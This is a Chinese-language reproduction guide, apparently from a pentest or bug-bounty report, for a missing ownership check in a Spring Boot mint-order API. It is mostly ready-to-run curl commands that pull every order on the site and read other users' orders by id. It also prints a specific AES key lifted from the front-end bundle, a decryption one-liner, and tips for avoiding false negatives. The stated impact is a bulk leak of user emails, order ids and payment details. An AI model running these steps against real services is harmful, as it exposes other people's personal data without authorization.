# 目标：<TARGET>（nanac/memenana 同类自研 Spring Boot 订单面）
# 漏洞：/mintOrder/all 与 /mintOrder/get/{id} 只校验登录，不校验订单归属
# 响应体：JSON 字符串形式的十六进制密文，AES-128-ECB，key 硬编码在前端 bundle

## 前置条件
- 任意普通用户 Bearer accessToken（admin=false 即可）
- 目标前端 bundle（首页 HTML 中引用的 /static/js/*.js 及懒加载 chunk）

## 0) 从 bundle 取响应解密 key（前端硬编码，非用户凭据）
curl -sS "https://<TARGET>/" -o index.html
grep -oE '/static/js/[A-Za-z0-9_.-]+\.js' index.html
# 下载上述 js 及 chunk，grep 32 位 hex / "AES" / "ECB" / "decrypt"，取与 AES-128-ECB 调用相邻的 key
# 本次目标实测：6DF3AE10ADB6B41405DE92C1300CEA6A（复现时以当次 bundle 现取为准，key 随构建可能变化）

## 1) 解密辅助（响应体是 JSON 字符串，先 unhex 再 AES-128-ECB）
# 把响应保存为 resp.txt 后：
python3 -c 'import sys,json,binascii;raw=sys.stdin.read().strip();sys.stdout.buffer.write(binascii.unhexlify(json.loads(raw) if raw.startswith(chr(34)) else raw))' < resp.txt > ct.bin
openssl enc -d -aes-128-ecb -K <32位hex-key> -in ct.bin -nopad
# 若环境有 pycryptodome，也可直接 AES.new(key, AES.MODE_ECB).decrypt(ct)

## 2) 列表：不传 query.userId（核心）
curl -sS -X POST "https://<TARGET>/mintOrder/all" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"page":0,"size":100,"sort":"createdAt,desc"}' -o mint_all.txt
# 期望 200；解密后 {"content":[{"id":"...","userId":"...","email":"...","mintActivity":"...","status":"...","payMethod":"..."}...],"totalElements":"<全站单量>"}
# 判据：content 中 userId 不止自己，且 totalElements 明显大于自己的订单数

## 3) 换第二个账号做同身份对照
curl -sS -X POST "https://<TARGET>/mintOrder/all" -H "Authorization: Bearer $TOKEN2" \
  -H 'Content-Type: application/json' \
  -d '{"page":0,"size":100,"sort":"createdAt,desc"}' -o mint_all_2.txt
# 期望：两次响应字节数完全相同、解密内容一致 → 与调用者身份无关，不是按会话过滤

## 4) 正向对照：显式传 query.userId，验证过滤条件存在
curl -sS -X POST "https://<TARGET>/mintOrder/all" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"page":0,"size":100,"sort":"createdAt,desc","query":{"userId":"<某他人uid>"}}'
# 期望：totalElements 等于该用户自己的单量（本次 17474519 为 34）
# 说明：缺省 query.userId 时服务端没有注入会话用户过滤，而不是参数被忽略

## 5) 详情：按 id 读他人订单
curl -sS -H "Authorization: Bearer $TOKEN" "https://<TARGET>/mintOrder/get/<他人订单id>" -o one.txt
# 期望 200；响应头 X-Uid 是调用者自己的 uid，但解密后 userId/email 是他人
# 不存在 id → 500 {"code":1009,"error":"No records found."}（可作存在性判据）
# 去掉 Authorization → 401（845B 统一鉴权页），说明接口在全局鉴权内，缺陷是归属校验缺失

## 常见失败原因
- 只看 HTTP 200 与密文长度：必须解密后才能判断是否拿到他人数据。
- size 太小或 page 从 1 开始：该类后端 PageQuery 通常 page 从 0 起，size 直接给 100/500。
- 请求体字段名错误：{"page":0,"size":100,"query":{}} 来自前端 Jackson PageQuery，不要猜成 pageNum/pageSize。
- 走本机代理可能返回代理页/401 假阴性，必要时 --noproxy '*' 直连。
- 若加 query.userId 后仍返回全量：说明参数名不是 userId 或过滤被彻底忽略，需回看 bundle 请求构造。

## 影响
任意登录用户可导出全站铸造订单（用户邮箱、订单 id、铸造活动、资产序号、支付方式与状态），
并可按 id 定向读取他人订单详情；属于水平越权/批量 PII 泄露。